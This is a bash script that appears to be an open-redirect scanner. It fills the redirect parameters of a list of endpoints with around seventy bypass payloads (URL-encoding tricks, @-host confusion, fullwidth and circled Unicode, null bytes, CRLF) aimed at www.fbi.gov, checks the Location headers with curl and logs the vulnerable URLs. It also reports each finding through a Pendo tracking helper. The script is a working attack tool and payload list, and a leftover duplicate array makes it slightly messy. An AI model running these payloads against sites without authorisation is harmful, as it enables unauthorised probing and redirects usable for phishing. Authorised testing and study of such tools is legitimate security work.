#!/bin/bash

################################
##### Open Redirect Finder #####
################################

# Source Pendo tracking utility
SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
source "${SCRIPT_DIR}/pendo-track.sh"

cat endpoints.txt | uro| gf redirect > endpoints-redirect.txt

# Array untuk menyimpan payload
payloads=(
    "https://www.fbi.gov"
    #!/bin/bash
)

# Output file
output_file="redirect-results.txt"

# Array untuk menyimpan payload
payloads=(
    # Awalan "https"
    "https://BASE_DOMAIN.www.fbi.gov"
    "https://BASE_DOMAIN/°www.fbi.gov"
    "https://BASE_DOMAIN%2ewww.fbi.gov"
    "https://BASE_DOMAIN@www.fbi.gov"
    "https://BASE_DOMAIN%40ⓦⓦⓦ。ⓕⓑⓘ。ⓖⓞⓥ"
    "https://www.fbi.gov?BASE_DOMAIN"
    "https://www.fbi.gov"
    "https://www%2efbi%2egov"
    "https://www.fbi.gov#BASE_DOMAIN"
    "https://www.fbi.gov?c=.BASE_DOMAIN"
    "https://www.fbi.gov%3F.BASE_DOMAIN"
    "https://www.fbi.gov%2523.BASE_DOMAIN"
    "https://www.fbi.gov.BASE_DOMAIN/"
    "https://www%E3%80%82fbi%E3%80%82gov%23.BASE_DOMAIN/"
    "https://%E2%93%A6%E2%93%A6%E2%93%A6.%E2%93%95%E2%93%91%E2%93%98.%E2%93%96%E2%93%9E%E2%93%A5"
    "https://%E2%93%A6%E2%93%A6%E2%93%A6%E3%80%82%E2%93%95%E2%93%91%E2%93%98%E3%80%82%E2%93%96%E2%93%9E%E2%93%A5"
    "https://ⓦⓦⓦ.ⓕⓑⓘ.ⓖⓞⓥ"
    "https://ⓦⓦⓦ。ⓕⓑⓘ。ⓖⓞⓥ"
    "https://www%E3%80%82fbi%E3%80%82gov"
    "https://www。fbi。gov"
    "https:\/\/%2F/www.fbi.gov"
    "https:\/\/BASE_DOMAIN@www.fbi.gov"
    "https:\/\/www.fbi.gov"
    "https:\/\/www%E3%80%82fbi%E3%80%82gov"
    "https:%E2%93%A6%E2%93%A6%E2%93%A6.%E2%93%95%E2%93%91%E2%93%98.%E2%93%96%E2%93%9E%E2%93%A5"
    "https:%E2%93%A6%E2%93%A6%E2%93%A6%E3%80%82%E2%93%95%E2%93%91%E2%93%98%E3%80%82%E2%93%96%E2%93%9E%E2%93%A5"
    "https:////www.fbi.gov"
    "https:BASE_DOMAIN@www.fbi.gov"
    "https:BASE_DOMAIN%40ⓦⓦⓦ。ⓕⓑⓘ。ⓖⓞⓥ"
    "https:ⓦⓦⓦ.ⓕⓑⓘ.ⓖⓞⓥ"
    "https:ⓦⓦⓦ。ⓕⓑⓘ。ⓖⓞⓥ"
    "https:www.fbi.gov"
    "https:www%E3%80%82fbi%E3%80%82gov"
    "https:www。fbi。gov"
    "https:\/%00/www.fbi.gov"
    "https:\/%07/www.fbi.gov"
    "https:\/%09/www.fbi.gov"
    "https:\/%0A/www.fbi.gov"
    "https:\/%0D/www.fbi.gov"
    "https:\/%2F/www.fbi.gov"
    "https:\/%5C/www.fbi.gov"
    "https%3A%2F%2Fwww.fbi.gov"
    "https://www%00.fbi%00.gov"

    # Tidak berawalan "https"
    "#www.fbi.gov"
    "#%20@www.fbi.gov"
    "\\\www.fbi.gov"
    "/\/\/\www.fbi.gov"
    "/\/\/\www%E3%80%82fbi%E3%80%82gov"
    "\/\/%2F/www.fbi.gov"
    "\/\/BASE_DOMAIN@www.fbi.gov"
    "\/\/www.fbi.gov"
    "\/\/www.fbi.gov"
    "\/\/google%E3%80%82com"
    "\/%00/www.fbi.gov"
    "\/%07/www.fbi.gov"
    "\/%09/www.fbi.gov"
    "\/%0A/www.fbi.gov"
    "\/%0D/www.fbi.gov"
    "\/%2F/www.fbi.gov"
    "\/%5C/www.fbi.gov"
    "/\/www%E3%80%82fbi%E3%80%82gov"
    "//google%E3%80%82com"
    "//www。fbi。gov"
    "//ⓦⓦⓦ.ⓕⓑⓘ.ⓖⓞⓥ"
    "//ⓦⓦⓦ。ⓕⓑⓘ。ⓖⓞⓥ"
    "//%E2%93%A6%E2%93%A6%E2%93%A6%E3%80%82%E2%93%95%E2%93%91%E2%93%98%E3%80%82%E2%93%96%E2%93%9E%E2%93%A5"
    "//%E2%93%A6%E2%93%A6%E2%93%A6.%E2%93%95%E2%93%91%E2%93%98.%E2%93%96%E2%93%9E%E2%93%A5"
    "%0D%0A/www.fbi.gov"
    "@www.fbi.gov"
    "%40%E2%80%AE@vog.ibf.www"
    "//www%00.fbi%00.gov"
)

# Loop through each endpoint in the file
while IFS= read -r endpoint; do
    # Extract base domain from endpoint
    base_domain=$(echo "$endpoint" | awk -F/ '{print $3}')

    # Loop through each payload
    for payload in "${payloads[@]}"; do
        # Replace "theirsite" in payload with base domain
        modified_payload=$(echo "$payload" | sed "s/BASE_DOMAIN/$base_domain/g")

        # Replace the redirect parameter with the modified payload URL
        modified_url=$(echo "$endpoint" | qsreplace "$modified_payload")

        # Fetch the headers of the modified URL
        response=$(curl -Is "$modified_url" 2>&1)

        # Check if the Location header contains the modified payload URL
        if echo "$response" | grep -q "Location: $modified_payload"; then
            # Print vulnerable endpoint and append to output file
            echo "VULN! $endpoint (Payload: $modified_payload)" >> "$output_file"
            # Pendo Track: open_redirect_found
            pendo_track "open_redirect_found" "{\"endpoint_url\":\"${endpoint}\",\"payload_used\":\"${modified_payload}\",\"base_domain\":\"${base_domain}\"}"
        fi
    done
done < endpoints-redirect.txt
